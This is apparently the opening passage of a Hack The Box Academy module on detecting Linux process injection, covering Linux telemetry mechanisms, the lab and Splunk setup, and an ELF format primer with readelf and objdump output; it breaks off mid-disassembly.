<!-- htb-academy-module: 316 -->

# Introduction
---

In terms of `evasion` and `execution techniques`, Process Injections on Linux have become very prevalent in the arsenal of advanced persistent threats (APTs) when it comes to attacking Linux `terminals`, `systems`, and `servers`. Indeed, Process Injection allows embedding malicious code into the memory space of a legitimate process, whether running or newly created, thereby bypassing potential endpoint protection tools and antivirus products that flag anomalous process spawns or monitor `system calls`, `library calls`, `network activity`, or `filesystem activity` for unknown/non-system processes.

Process injection has traditionally been more common on Windows, where the operating model, abstraction layers, and separation of concerns make its sub-techniques easier to implement. However, as noted in the MITRE ATT&CK framework under Technique [T1055](https://attack.mitre.org/techniques/T1055/), this technique is also highly effective across Linux environments such as `enterprise servers`, `cloud infrastructures`, and `IoT devices`, where Linux deployments are far more widespread than Windows. As a result, understanding the different process injection detection methods on Linux and their detection opportunities has become essential for blue team-side crews, SOC analysts, detection engineers, threat researchers, and malware analysts.

To highlight the prevalence of process injection attacks on Linux systems, we can consider the [2020–2021 espionage campaign](https://cloud.google.com/blog/topics/threat-intelligence/suspected-apt-actors-leverage-bypass-techniques-pulse-secure-zero-day) in which the Chinese-linked group [UNC2630](https://malpedia.caad.fkie.fraunhofer.de/actor/unc2630) (G1007, suspected ties to [APT5](https://attack.mitre.org/groups/G1023/)) deployed the [PACEMAKER](https://attack.mitre.org/software/S1109/) malware. This malware uses the `ptrace` system call to attach to target processes and read their memory contents for credential exfiltration. Memory reading was performed via `/proc/<pid>/mem` to avoid using sensitive system calls such as `process_vm_readv` or the ptrace option `PTRACE_PEEKDATA`. Throughout this module, we will examine in detail, using practical examples, how these two techniques are carried out and which high/low-level mechanisms can support their detection.

---
## Linux Telemetry Collection Mechanisms/Technologies

### Telemetry Matters: Linux vs Windows

Linux stands out from Windows due to the `richness` and `extensiveness` of its telemetry, which is available at multiple abstraction levels of the operating system and easily accessible. This makes Linux particularly well-suited for comprehensive system monitoring. On Windows, a similar capability is offered by [Event Tracing for Windows (ETW)](https://www.ired.team/miscellaneous-reversing-forensics/windows-kernel-internals/etw-event-tracing-for-windows-101), which provides a powerful framework for collecting detailed events across the system, including `system calls`, `network activity`, `file access`, and `process manipulation`. However, ETW has significant limitations when it comes to capturing raw syscalls. For instance, ETW-TI, one of the few providers reporting parameters for sensitive syscalls like memory manipulation or thread creation, requires a Microsoft-signed consumer and an ELAM driver, and both of which must pass [WHQL testing](https://en.wikipedia.org/wiki/WHQL_Testing) processes, making it complex and largely inaccessible for individual users wishing to implement telemetry collection mechanisms for security monitoring by themselves.

For simpler user-mode syscall capture, Windows security products often rely on more `invasive techniques`, such as hooking functions at the [ntdll.dll](https://en.wikipedia.org/wiki/Microsoft_Windows_library_files#:~:text=%5Bedit%5D-,NTDLL.DLL,-%5Bedit%5D) level, which implements syscall instructions, to redirect execution flow toward analysis routines embedded in DLLs injected by the security product. This approach of `active`, `invasive monitoring` is common in endpoint security solutions that are also operating at the user-mode level.

In contrast, Linux allows syscall interception easily, efficiently, and with minimal overhead through several kernel-integrated mechanisms, without affecting process performance. Even for complex advanced tasks like developing [eBPF](https://en.wikipedia.org/wiki/EBPF) kernel modules, Linux provides open-source access, extensive documentation, and numerous community examples and projects, offering a clear advantage over Windows in terms of flexibility and accessibility for deep monitoring and telemetry for security purposes.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">The Hack The Box Academy modules, <a href="https://academy.hackthebox.com/course/preview/windows-kernel-telemetry--detection-techniques"><code>Windows Kernel Telemetry & Detection Techniques</code></a> and <a href="https://academy.hackthebox.com/course/preview/windows-low-level-detectability"><code>Windows Low-Level Detectability</code></a> highlight the full range of telemetry capabilities from an extremely low-level perspective, covering both the kernel and user-space layers of the <code>Windows</code> operating system.
</p>
    </div>
</div>


### Linux Telemetry Collection Mechanisms

As discussed earlier, the Linux kernel offers a wide range of telemetry collection mechanisms for deep visibility into the operating system activity, ranging from kernel-level events to user-level ones. The following table summarizes some of these technologies, their purpose, and common tools used to interact with them:

| Technology/Mechanism | Description | Tools for Interaction |
| :--- | :--- | :--- |
| [`eBPF (extended Berkeley Packet Filter)`](https://www.datadoghq.com/knowledge-center/ebpf/) | A revolutionary technology that allows sandboxed programs to run in the Linux kernel without changing the kernel source code or loading kernel modules. Provides safe, efficient, and low-overhead observability. | `BCC (BPF Compiler Collection)`: Tools for BPF-based Linux IO analysis, networking, monitoring.<br>`bpftrace`: High-level tracing language for Linux.<br>[Falco](https://falco.org/): Cloud-native security tool for runtime threat detection.<br>[Cilium](https://cilium.io/): eBPF-based networking, security, and observability.<br>[Pixie](https://px.dev/): Kubernetes observability platform.<br>[Tracee](https://www.aquasec.com/products/tracee/): eBPF threat dectection engine. |
| `Kprobes` | A kernel debugging mechanism that allows dynamic breakpoints anywhere in the kernel (except marked areas). It can instrument function entry (kprobes) and return (kretprobes) . | [SystemTap](https://docs.redhat.com/en/documentation/Red_Hat_Enterprise_Linux/7/html-single/SystemTap_Beginners_Guide/index.html): Script-based tracing and probing tool that can use kprobes.<br>[perf-probe](https://man7.org/linux/man-pages/man1/perf-probe.1.html): Command to define dynamic tracepoints using kprobes.<br>[BCC tools](https://github.com/iovisor/bcc): Many tools in the BCC collection rely on kprobes. |
| `Kernel Tracepoints` | Static instrumentation points are placed at strategic locations in the kernel code. They have a stable ABI and a lower performance impact compared to dynamic probes but are limited to predefined locations. | [perf](https://en.wikipedia.org/wiki/Perf_(Linux)): The Linux performance counter subsystem that can record and analyze tracepoints.<br>[`trace-cmd`](https://opensource.com/article/21/7/linux-kernel-trace-cmd): A front-end for the Ftrace kernel tracer, which uses tracepoints.<br>`LTTng`: A tracing framework that efficiently collects kernel tracepoints. |
| `Auditd (Linux Audit Framework)` | A subsystem that logs security-relevant events at the system call level. It provides detailed, configurable audit trails for compliance and security monitoring. | `auditctl`: Utility to control the audit daemon's behavior and add rules.<br>`ausearch`: Tool to query the audit daemon logs.<br>`aureport`: Tool to generate summary reports from audit logs. |
| `Ftrace` | A built-in Linux kernel tracer designed to help developers discover what is happening inside the kernel. It is particularly useful for tracing the flow of functions and interrupts. | `trace-cmd`: Command-line interface for Ftrace.<br>`Kernel debugfs`: Direct interaction via the `/sys/kernel/debug/tracing` directory. |
| `perf_events` | The Linux performance counter subsystem, which provides a rich set of tools for monitoring hardware performance counters, software events, and tracepoints. | `perf`: The main command-line tool for performance analysis (`perf stat`, `perf record`, `perf report`). |
| `Uprobes` | The user-space equivalent of kprobes allows dynamic instrumentation of user-space applications at function entry and return points. | `SystemTap`: Supports user-space probing via uprobes.<br>`perf probe`: Can define dynamic tracepoints in user applications.<br>`GDB`: The GNU Debugger can use similar mechanisms. |
| `Linux Security Modules (LSM)` | A framework that provides hooks for security modules to enforce mandatory access control policies in the Linux kernel (e.g., `SELinux`, `AppArmor`). | [`SELinux`](https://www.redhat.com/en/topics/linux/what-is-selinux): Security-Enhanced Linux.<br>[`AppArmor`](https://apparmor.net/): Application Armor.<br>`getenforce/setenforce`: Commands to control SELinux state. |

---
## Module Lab

The Ubuntu VM `ACADEMY-LINUX-PROCINJECT` accompanies this module and will be used to follow all the steps presented throughout it by connecting via `SSH`.

All the resources you need, which will be used throughout this module, are located in the `/home/lab_adm/htb/` directory. The user `lab_adm` has sudo privileges. Each section specifies the exact path of the resources used at the beginning of the section. The `protections-artifacts` folder is a clone of the [Elastic repository](https://github.com/elastic/protections-artifacts/). The `/protections-artifacts/yara/rules/` directory contains only the YARA rules from the repository that are applicable to Linux.

```shell
├── htb
│   ├── challenges
│   ├── elf_101
│   ├── fileless
│   ├── got_hijack
│   ├── inotify
│   ├── ld_preload
│   ├── PANIX
│   ├── plt_hijack
│   ├── ptrace
│   ├── ret_hijack
│   ├── rop
│   ├── skills-assessment
│   ├── tracepoints
│   ├── utils
│   ├── vdso_hijack
├── protections-artifacts
│   ├── behavior
│   ├── LICENSE.txt
│   ├── ransomware
│   ├── README.md
│   └── yara
└── splunk
```

### Splunk Instance

The lab also includes a Splunk instance accessible on port `8000` of the lab VM that accompanies this module, which you will also need for the Skills Assessment part. You have admin rights on the instance, which you can connect to directly as an administrator.

![Splunk Enterprise home dashboard for admin showing empty bookmarks and recommendations.](images/module-316-003.png)

Splunk is configured to index both `/var/log/audit/audit.log`, the default logging file for `auditd`, and `/home/lab_adm/htb/skills-assessment/incident_auditd_logs.txt`, which you will need for the skills assessment at the end of the module.

![Splunk inputs list highlighting two sources: incident_auditd_logs.txt and /var/log/audit/audit.log.](images/module-316-002.png)

You can add or modify indexed files from `Settings -> Data Inputs -> Files & Directories.`

You can thus perform a search on the indexed files from the Splunk `home page -> Search & Reporting`.

![Splunk search for sourcetype='linux_audit' showing 8,301 events with SSH audit logs.](images/module-316-001.png)

---

Note that this module assumes you already have some experience with the `C programming language`, a basic understanding of debugging and GDB, and that you have completed the modules listed in the preface.


# Executable Linkable Format (ELF)
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
        Then, let's SSH into the Target IP using the provided credentials. 
        The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **program.c**: `/home/lab_adm/htb/elf_101/program.c`
- **program**: `/home/lab_adm/htb/elf_101/program`

---

## ELF 101

The `Executable and Linkable Format (ELF)` stands as the de facto standard for executable binaries, `object code` files, and `shared libraries` on Unix-like operating systems, particularly Linux, providing a flexible and portable structure that underpins the kernel's ability to load and execute programs. In the following section, we will examine some of the structures and data that make up an ELF file to better understand how they operate. The ELF format is quite complex and demanding to comprehend but approachable, and our goal is not to provide an exhaustive overview of the ELF format, since many resources already cover it thoroughly, but to understand the organization of the aspects we will use or target later.

The [Executable and Linkable Format](https://en.wikipedia.org/wiki/Executable_and_Linkable_Format) is the standard file format used on Linux for `programs` and `libraries`. An ELF file contains several structures that together define how the kernel loads and executes the program. We can check whether a file follows the ELF format using the `file` command:

```shell
lab_adm@ubuntu:~/htb/elf_101$ file $(which apt)

/usr/bin/apt: ELF 64-bit LSB shared object, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=177a4a81e3f83f5636feccc85d446f241b266a41, for GNU/Linux 3.2.0, stripped
```

This command verifies that `/usr/bin/apt` is a 64-bit ELF shared object, dynamically linked with the interpreter `/lib64/ld-linux-x86-64.so.2`. The `file` command provides a quick way to confirm the file format, architecture, and linking type, along with additional metadata such as the build ID and target Linux version.

The diagram below shows how an ELF file is structured and organized. It consists of four primary components: the `executable header`, the `program headers`, the `sections`, and the `section header table`. Each of these elements plays a specific role in defining how the binary is interpreted and executed by the system. We will take a closer look at some of them to better understand their purpose within the overall file layout.

![Diagram of a 64-bit ELF file layout. Left column shows stacked blocks: Executable Header (Elf64_Ehdr), Program Headers containing multiple Program Header (Elf64_Phdr) entries, Sections (.text, .rodata, .data, .plt, .plt.got, .got, .bss, …), and the Section Header Table with multiple Section Header (Elf64_Shdr) entries. Dashed callouts on the right list key struct fields for Elf64_Ehdr (e_ident, e_type, e_machine, e_version, e_entry, e_phoff, e_shoff, e_flags, e_ehsize, e_phentsize, e_phnum, e_shentsize, e_shnum, e_shstrndx) and for Elf64_Phdr (p_type, p_flags, p_offset, p_vaddr, p_paddr, p_filesz, p_memsz, p_align).](images/module-316-004.png)

Each file following the ELF format includes the following components, in the following order:

### 1. Executable Header

Each ELF-formatted file includes an `executable header`, which serves to identify the file as an ELF through the characters "ELF" at its beginning and to specify the type of ELF file (executable, shared object, relocatable, core dump, etc.). The layout of the executable header is defined by the `Elf64_Ehdr` structure:

```c
typedef struct
{
  unsigned char e_ident[EI_NIDENT];     
  Elf64_Half    e_type;                 
  Elf64_Half    e_machine;              
  Elf64_Word    e_version;              
  Elf64_Addr    e_entry;                
  Elf64_Off     e_phoff;                
  Elf64_Off     e_shoff;                
  Elf64_Word    e_flags;                
  Elf64_Half    e_ehsize;               
  Elf64_Half    e_phentsize;            
  Elf64_Half    e_phnum;                
  Elf64_Half    e_shentsize;            
  Elf64_Half    e_shnum;                
  Elf64_Half    e_shstrndx;             
} Elf64_Ehdr;
```

This C structure defines the layout of the ELF executable header for 64-bit systems. The `e_ident` field contains the magic number and file metadata, such as architecture and endianness. Fields like `e_type` and `e_machine` specify the file type and target architecture, respectively, while `e_entry` indicates the relative offset where program execution begins. Offsets like `e_phoff` and `e_shoff` point to the program and section header tables, and fields like `e_phnum` and `e_shnum` indicate their respective counts.

The following table illustrates the purpose of each field in the `Elf64_Ehdr` structure along with its possible values:

| Field         | Possible Values / Description                                                                                                                                                                                                                                                                                                                                                                    |
| ------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| `e_ident`     | 16-byte identification array: <br>• `EI_MAG0..EI_MAG3` = 0x7F, 'E', 'L', 'F' → ELF magic number.<br>• `EI_CLASS` = `ELFCLASS64` → 64-bit ELF.<br>• `EI_DATA` = `ELFDATA2LSB` (little-endian) or `ELFDATA2MSB` (big-endian).<br>• `EI_VERSION` = 1 → current version.<br>• `EI_OSABI` = 0..255 → target OS ABI, e.g., `ELFOSABI_SYSV` = 0.<br>• `EI_ABIVERSION` = ABI version number (usually 0). |
| `e_type`      | Object file type:<br>• `ET_NONE` = 0 → no file type.<br>• `ET_REL` = 1 → relocatable file.<br>• `ET_EXEC` = 2 → executable file.<br>• `ET_DYN` = 3 → shared object file.<br>• `ET_CORE` = 4 → core dump.<br>• `ET_LOOS..ET_HIOS` → OS-specific.<br>• `ET_LOPROC..ET_HIPROC` → processor-specific.                                                                                                |
| `e_machine`   | Target architecture:<br>• `EM_NONE` = 0 → no machine.<br>• `EM_X86_64` = 62 → x86-64 architecture.<br>• `EM_AARCH64` = 183 → ARM64.<br>• Many others defined in the ELF spec.                                                                                                                                                                                                                    |
| `e_version`   | File version:<br>• `EV_NONE` = 0 → invalid.<br>• `EV_CURRENT` = 1 → current version.                                                                                                                                                                                                                                                                                                             |
| `e_entry`     | Virtual address of the entry point where execution starts.                                                                                                                                                                                                                                                                                                                                       |
| `e_phoff`     | Offset in bytes from the start of the file to the program header table.                                                                                                                                                                                                                                                                                                                          |
| `e_shoff`     | Offset in bytes from the start of the file to the section header table.                                                                                                                                                                                                                                                                                                                          |
| `e_flags`     | Processor-specific flags (depends on `e_machine`).                                                                                                                                                                                                                                                                                                                                               |
| `e_ehsize`    | Size of the ELF header in bytes (usually 64 for 64-bit).                                                                                                                                                                                                                                                                                                                                         |
| `e_phentsize` | Size of a single program header entry.                                                                                                                                                                                                                                                                                                                                                           |
| `e_phnum`     | Number of entries in the program header table.                                                                                                                                                                                                                                                                                                                                                   |
| `e_shentsize` | Size of a single section header entry.                                                                                                                                                                                                                                                                                                                                                           |
| `e_shnum`     | Number of entries in the section header table.                                                                                                                                                                                                                                                                                                                                                   |
| `e_shstrndx`  | Index of the section header that contains the section name string table. |


We can inspect the ELF executable header using the `readelf` command and the `-h` option. Here, the output confirms that `ping` is a 64-bit ELF file. The `Type` field indicates it is a `DYN` file, meaning it is a `shared object` or `position-independent executable`. The `Machine` (`e_machine`) field specifies the target architecture, and the `Entry Point` (`e_entry`) gives the offset where execution begins. At runtime, the kernel maps the program into the process’s address space, and the user-space runtime base address is randomly assigned by the loader if [ASLR](https://en.wikipedia.org/wiki/Address_space_layout_randomization) is enabled. Execution starts from this base address plus the entry point offset.

```shell
lab_adm@ubuntu:~/htb/elf_101$ readelf -h /bin/ping

ELF Header:
  Magic:   7f 45 4c 46 02 01 01 00 00 00 00 00 00 00 00 00 
  Class:                             ELF64
  Data:                              2's complement, little endian
  Version:                           1 (current)
  OS/ABI:                            UNIX - System V
  ABI Version:                       0
  Type:                              DYN (Shared object file)
  Machine:                           Advanced Micro Devices X86-64
  Version:                           0x1
  Entry point address:               0x4800
  Start of program headers:          64 (bytes into file)
  Start of section headers:          70920 (bytes into file)
  Flags:                             0x0
  Size of this header:               64 (bytes)
  Size of program headers:           56 (bytes)
  Number of program headers:         13
  Size of section headers:           64 (bytes)
  Number of section headers:         29
  Section header string table index: 28
```

The entry point at `0x4800` indicates where execution starts, and the offsets for program and section headers (`64` and `70920` bytes, respectively) guide the kernel to the relevant tables while mapping the segments into memory. The kernel, with the help of the loader, sets up the process’s virtual address space, determining the runtime addresses for the `text`, `data`, and `dynamic sections` before transferring control to the entry point.

We can also view the "ELF" string at the beginning of the file using `xxd` as follows:

```shell
lab_adm@ubuntu:~/htb/elf_101$ xxd /bin/ping | head

00000000: 7f45 4c46 0201 0100 0000 0000 0000 0000  .ELF............
00000010: 0300 3e00 0100 0000 0048 0000 0000 0000  ..>......H......
```

The `xxd` command dumps the initial bytes of `/bin/ping`, showing the ELF magic number (`7f 45 4c 46`, or `0x7F` followed by "ELF") at its start, confirming the file’s format. This is part of the `e_ident` field in the executable header.

### 2. Program Headers

The `Program Headers` section contains one or more `Elf64_Phdr` structures, which help define the parts of an ELF file that can be loaded into memory to run a program. Each `Elf64_Phdr` tells the kernel where to place a segment (like `code` or `data`) in the program's virtual memory, including details like the segment's `starting point` in the file, its memory address, its size in both the file and memory, access permissions (e.g., `read` or `write`, `executable` or not), and alignment needs. These structures guide the dynamic linker and the kernel's ELF loader to correctly set up and organize the program's resources when it starts.

```c
typedef struct {
        Elf64_Word      p_type;  
        Elf64_Word      p_flags;
        Elf64_Off       p_offset;
        Elf64_Addr      p_vaddr;
        Elf64_Addr      p_paddr;
        Elf64_Xword     p_filesz;
        Elf64_Xword     p_memsz;
        Elf64_Xword     p_align;
} Elf64_Phdr;
```

This C structure defines the layout of a program header entry for 64-bit ELF files. The `p_type` field specifies the segment type (e.g., `LOAD`, `INTERP`), `p_flags` sets permissions (read, write, execute), and fields like `p_offset`, `p_vaddr`, and `p_filesz`/`p_memsz` describe the segment’s location and size in the file and memory, respectively.

The following command uses `readelf` to display the program headers of `apt` using the `-l` option. It shows that the ELF type is `DYN`, indicating it is a shared object, with an entry point at `0x24c0`, and contains `13 program headers`. This information is obtained from the ELF's executable header.

```shell
lab_adm@ubuntu:~/htb/elf_101$ readelf -l $(which apt)

Elf file type is DYN (Shared object file)
Entry point 0x24c0
There are 13 program headers, starting at offset 64

Program Headers:
  Type           Offset             VirtAddr           PhysAddr
                 FileSiz            MemSiz              Flags  Align
  PHDR           0x0000000000000040 0x0000000000000040 0x0000000000000040
                 0x00000000000002d8 0x00000000000002d8  R      0x8
  INTERP         0x0000000000000318 0x0000000000000318 0x0000000000000318
                 0x000000000000001c 0x000000000000001c  R      0x1
      [Requesting program interpreter: /lib64/ld-linux-x86-64.so.2]
  LOAD           0x0000000000000000 0x0000000000000000 0x0000000000000000
                 0x0000000000001590 0x0000000000001590  R      0x1000
  LOAD           0x0000000000002000 0x0000000000002000 0x0000000000002000
                 0x0000000000000c95 0x0000000000000c95  R E    0x1000
  LOAD           0x0000000000003000 0x0000000000003000 0x0000000000003000
                 0x00000000000006ae 0x00000000000006ae  R      0x1000
  LOAD           0x0000000000003c20 0x0000000000004c20 0x0000000000004c20
                 0x00000000000003f8 0x0000000000000580  RW     0x1000
  DYNAMIC        0x0000000000003c38 0x0000000000004c38 0x0000000000004c38
                 0x0000000000000240 0x0000000000000240  RW     0x8
  NOTE           0x0000000000000338 0x0000000000000338 0x0000000000000338
                 0x0000000000000020 0x0000000000000020  R      0x8
  NOTE           0x0000000000000358 0x0000000000000358 0x0000000000000358
                 0x0000000000000044 0x0000000000000044  R      0x4
  GNU_PROPERTY   0x0000000000000338 0x0000000000000338 0x0000000000000338
                 0x0000000000000020 0x0000000000000020  R      0x8
  GNU_EH_FRAME   0x00000000000033c4 0x00000000000033c4 0x00000000000033c4
                 0x000000000000006c 0x000000000000006c  R      0x4
  GNU_STACK      0x0000000000000000 0x0000000000000000 0x0000000000000000
                 0x0000000000000000 0x0000000000000000  RW     0x10
  GNU_RELRO      0x0000000000003c20 0x0000000000004c20 0x0000000000004c20
                 0x00000000000003e0 0x00000000000003e0  R      0x1

 Section to Segment mapping:
  Segment Sections...
   00     
   01     .interp 
   02     .interp .note.gnu.property .note.gnu.build-id .note.ABI-tag .gnu.hash .dynsym .dynstr .gnu.version .gnu.version_r .rela.dyn .rela.plt 
   03     .init .plt .plt.got .plt.sec .text .fini 
   04     .rodata .eh_frame_hdr .eh_frame .gcc_except_table 
   05     .init_array .fini_array .dynamic .got .data .bss 
   06     .dynamic 
   07     .note.gnu.property 
   08     .note.gnu.build-id .note.ABI-tag 
   09     .note.gnu.property 
   10     .eh_frame_hdr 
   11     
   12     .init_array .fini_array .dynamic .got 
```

The command above displays the program headers of `/usr/bin/apt`, revealing segment types such as `PHDR`, `INTERP`, and multiple `LOAD` segments with different permissions (`read`, `execute`, `write`). The `INTERP` segment identifies the dynamic linker used at runtime, while the section-to-segment mapping associates specific sections like `.text` and `.data` with their corresponding segments. This output demonstrates how the kernel and the loader leverage program headers to correctly map the binary into the process’s memory space.

Each program header describes a `segment`, specifying its type, location in the file, virtual/physical address offset, size, and access permissions. The following table describes the role of each program header displayed by `readelf` in the previous command:

| Program Header | Purpose                                                                                              |
| -------------- | ---------------------------------------------------------------------------------------------------- |
| `PHDR`         | Points to the table of program headers; tells the system loader where the other headers are located. |
| `INTERP`       | Specifies the dynamic loader (e.g., `/lib64/ld-linux-x86-64.so.2`) used to run this binary.          |
| `LOAD (R)`     | Read-only segment containing metadata or code; mapped with read permission.                          |
| `LOAD (R E)`   | Executable segment containing the program’s `.text` code; mapped with read and execute permissions.  |
| `LOAD (R)`     | Additional read-only data or code; mapped with read permission.                                      |
| `LOAD (RW)`    | Writable segment for `.data` and `.bss`; mapped with read and write permissions.                     |
| `DYNAMIC`      | Holds dynamic linking information, such as symbol tables and relocation entries.                                |
| `NOTE`         | Stores auxiliary information, such as build IDs or ABI notes.                                               |
| `NOTE`         | Extra metadata for debugging or identification purposes.                                             |
| `GNU_PROPERTY` | Contains OS- or CPU-specific properties.                                                             |
| `GNU_EH_FRAME` | Stores exception handling and stack unwinding information.                                           |
| `GNU_STACK`    | Defines stack memory permissions (e.g., non-executable).                                             |
| `GNU_RELRO`    | Marks memory regions as read-only after relocation to protect dynamic linking structures.               |

### 3. Sections

Within an ELF file, sections are `contiguous`, `separate` compartments that hold different parts of a program required for its execution, each containing a specific type of data. For example, in most ELF files (and similarly to [PE](https://en.wikipedia.org/wiki/Portable_Executable) files on Windows), the program's executable code resides in the `.text` section, though this section may be absent in stripped or packed binaries. The following table shows the name and role of sections that are commonly found in ELF files:

| Section Name      | Purpose                                                             |
|------------------|---------------------------------------------------------------------|
| `.interp`         | Points to the program that loads and runs the application.          |
| `.dynsym`         | Lists symbols needed for shared libraries and runtime linking.     |
| `.dynstr`         | Stores the names of symbols used in dynamic linking.                   |
| `.rela.dyn`       | Holds data for updating addresses during dynamic linking.          |
| `.rela.plt`       | Contains address updates for the Procedure Linkage Table (PLT).   |
| `.init`           | Code that runs before the main program starts.                     |
| `.plt`            | Procedure Linkage Table for handling function calls dynamically.  |
| `.plt.got`        | Global Offset Table entries for PLT (used in some systems).       |
| `.plt.sec`        | PLT entries compatible with Intel Control-flow Enforcement Technology (CET). To be seen as an extension of the standard PLT <i>(more on this later in this module)</i>. |
| `.text`           | The main program code that gets executed.                          |
| `.fini`           | Code that runs after the main program finishes.                    |
| `.rodata`         | Stores read-only data, like constants and text strings.           |
| `.eh_frame_hdr`   | Header for data used in exception handling and stack unwinding.    |
| `.eh_frame`       | Data for managing exceptions and unwinding the stack.             |
| `.init_array`     | List of pointers to functions that run at program startup.        |
| `.fini_array`     | List of pointers to functions that run when the program ends.     |
| `.dynamic`        | Information for the runtime linker to manage dynamic linking.     |
| `.got`            | Global Offset Table for resolving symbol addresses dynamically.   |
| `.got.plt`        | GOT entries specifically for PLT address updates.                |
| `.data`           | Stores initialized data that the program can modify.              |
| `.bss`            | Holds uninitialized data, set to zero when the program starts.    |
| `.shstrtab`       | Stores names of sections in the section header table.             |

We can statically dump and examine the sections of a specific ELF-formatted file using the `readelf` command as follows. The command also indicates the number of section headers. The `program`'s ELF image contains 32 sections. This information is derived from the executable header, specifically from its `e_shnum` field.

```shell
lab_adm@ubuntu:~/htb/elf_101$ readelf -S ./program --wide

There are 32 section headers, starting at offset 0x3a58:

Section Headers:
  [Nr] Name              Type            Address          Off    Size   ES Flg Lk Inf Al
  [ 0]                   NULL            0000000000000000 000000 000000 00      0   0  0
  [ 1] .interp           PROGBITS        0000000000000318 000318 00001c 00   A  0   0  1
  [ 2] .note.gnu.property NOTE            0000000000000338 000338 000020 00   A  0   0  8
  [ 3] .note.gnu.build-id NOTE            0000000000000358 000358 000024 00   A  0   0  4
  [ 4] .note.ABI-tag     NOTE            000000000000037c 00037c 000020 00   A  0   0  4
  [ 5] .gnu.hash         GNU_HASH        00000000000003a0 0003a0 000024 00   A  6   0  8
  [ 6] .dynsym           DYNSYM          00000000000003c8 0003c8 0000f0 18   A  7   1  8
  [ 7] .dynstr           STRTAB          00000000000004b8 0004b8 000097 00   A  0   0  1
  [ 8] .gnu.version      VERSYM          0000000000000550 000550 000014 02   A  6   0  2
  [ 9] .gnu.version_r    VERNEED         0000000000000568 000568 000020 00   A  7   1  8
  [10] .rela.dyn         RELA            0000000000000588 000588 0000c0 18   A  6   0  8
  [11] .rela.plt         RELA            0000000000000648 000648 000060 18  AI  6  25  8
  [12] .init             PROGBITS        0000000000001000 001000 00001b 00  AX  0   0  4
  [13] .plt              PROGBITS        0000000000001020 001020 000050 10  AX  0   0 16
  [14] .plt.got          PROGBITS        0000000000001070 001070 000010 10  AX  0   0 16
  [15] .plt.sec          PROGBITS        0000000000001080 001080 000040 10  AX  0   0 16
  [16] .text             PROGBITS        00000000000010c0 0010c0 0001e5 00  AX  0   0 16
  [17] .fini             PROGBITS        00000000000012a8 0012a8 00000d 00  AX  0   0  4
  [18] .rodata           PROGBITS        0000000000002000 002000 000062 00   A  0   0  4
  [19] .eh_frame_hdr     PROGBITS        0000000000002064 002064 000044 00   A  0   0  4
  [20] .eh_frame         PROGBITS        00000000000020a8 0020a8 000108 00   A  0   0  8
  [21] .init_array       INIT_ARRAY      0000000000003de8 002de8 000008 08  WA  0   0  8
  [22] .fini_array       FINI_ARRAY      0000000000003df0 002df0 000008 08  WA  0   0  8
  [23] .dynamic          DYNAMIC         0000000000003df8 002df8 0001e0 10  WA  7   0  8
  [24] .got              PROGBITS        0000000000003fd8 002fd8 000028 08  WA  0   0  8
  [25] .got.plt          PROGBITS        0000000000004000 003000 000038 08  WA  0   0  8
  [26] .data             PROGBITS        0000000000004038 003038 000010 00  WA  0   0  8
  [27] .bss              NOBITS          0000000000004048 003048 000008 00  WA  0   0  1
  [28] .comment          PROGBITS        0000000000000000 003048 00002b 01  MS  0   0  1
  [29] .symtab           SYMTAB          0000000000000000 003078 000678 18     30  47  8
  [30] .strtab           STRTAB          0000000000000000 0036f0 000241 00      0   0  1
  [31] .shstrtab         STRTAB          0000000000000000 003931 000123 00      0   0  1
Key to Flags:
  W (write), A (alloc), X (execute), M (merge), S (strings), I (info),
  L (link order), O (extra OS processing required), G (group), T (TLS),
  C (compressed), x (unknown), o (OS specific), E (exclude),
  l (large), p (processor specific)
```

The `readelf -S` command above dumps the section headers of the `program` binary, revealing 32 sections with details like type, address, offset, size, and flags. For example, `.text` contains executable code, while `.bss` holds uninitialized data. The `e_shnum` field from the executable header confirms the number of sections.

The `Elf64_Shdr` C structure defines the layout of a section header for 64-bit ELF files. Fields like `sh_name` and `sh_type` identify the section and its purpose, while `sh_addr` and `sh_offset` specify its memory and file locations, respectively. The `sh_flags` field indicates permissions, such as executable or writable.

```c
typedef struct
{
  Elf64_Word    sh_name;                /* Section name (string tbl index) */
  Elf64_Word    sh_type;                /* Section type */
  Elf64_Xword   sh_flags;               /* Section flags */
  Elf64_Addr    sh_addr;                /* Section virtual addr at execution */
  Elf64_Off     sh_offset;              /* Section file offset */
  Elf64_Xword   sh_size;                /* Section size in bytes */
  Elf64_Word    sh_link;                /* Link to another section */
  Elf64_Word    sh_info;                /* Additional section information */
  Elf64_Xword   sh_addralign;           /* Section alignment */
  Elf64_Xword   sh_entsize;             /* Entry size if section holds table */
} Elf64_Shdr;
```

#### Examining the `.init` and `.fini` sections content

Sections content can be observed with `objdump`. For instance, the `.init` and `.fini` sections contain code to manage the program's lifecycle. The `.init` section executes before the main function, handling `initialization tasks` such as setting up the `runtime environment`, `loading shared libraries`, or preparing `global variables`. Its disassembly shows stack allocation, a function pointer check, and a call to initialize resources. Conversely, the `.fini` section runs after the `main` function terminates, performing cleanup tasks like releasing resources or finalizing the runtime environment, with simpler code managing stack operations and returning. These sections ensure the program starts and ends cleanly.

The following `objdump` commands disassemble both the `.init` and `.fini` sections of the `program` binary, showing their raw contents and Intel-syntax assembly. The `.init` section includes initialization logic, such as a function call to set up the environment, while `.fini` performs `minimal` cleanup, primarily managing the stack.

```shell
lab_adm@ubuntu:~/htb/elf_101$ objdump -s -j .init -d ./program -M intel

./program:     file format elf64-x86-64

Contents of section .init:
 1000 f30f1efa 4883ec08 488b05d9 2f000048  ....H...H.../..H
 1010 85c07402 ffd04883 c408c3             ..t...H....     

Disassembly of section .init:
0000000000001000 <.init>:
    1000:       f3 0f 1e fa             endbr64 
    1004:       48 83 ec 08             sub    rsp,0x8
    1008:       48 8b 05 d9 2f 00 00    mov    rax,QWORD PTR [rip+0x2fd9]        # 3fe8 <printf@plt+0x2f38>
    100f:       48 85 c0                test   rax,rax
    1012:       74 02                   je     1016 <__cxa_finalize@plt-0x5a>
    1014:       ff d0                   call   rax
    1016:       48 83 c4 08             add    rsp,0x8
